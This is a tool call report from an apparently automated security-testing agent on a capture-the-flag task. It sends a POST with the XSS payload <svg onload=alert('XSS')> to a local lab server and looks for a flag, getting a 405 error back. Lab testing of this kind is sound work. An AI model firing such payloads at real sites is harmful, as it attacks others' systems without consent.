# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-5
- **Identifier**: post_form_xss_flag_check
- **Call ID**: 3ENiTycAK8HHDUaCV7oUO3REBrd

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
https: auto
keyword: flag
method: POST
post-params: name=<svg onload=alert('XSS')>
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32806/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32806/page)
[info] request packet (288 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32806
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 44

name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E
[info] remote 127.0.0.1:32806 is open
[info] dns: 156ns, connect: 162.995µs, server: 4.524286ms, total: 5.653669ms
[info] response: HTTP/1.0 405 METHOD NOT ALLOWED (body size: 178)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-3358137360.txt
[info] response packet (376 bytes):
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 03:30:39 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>

[info] searching keyword pattern: flag
``````````

## STDERR

(empty)
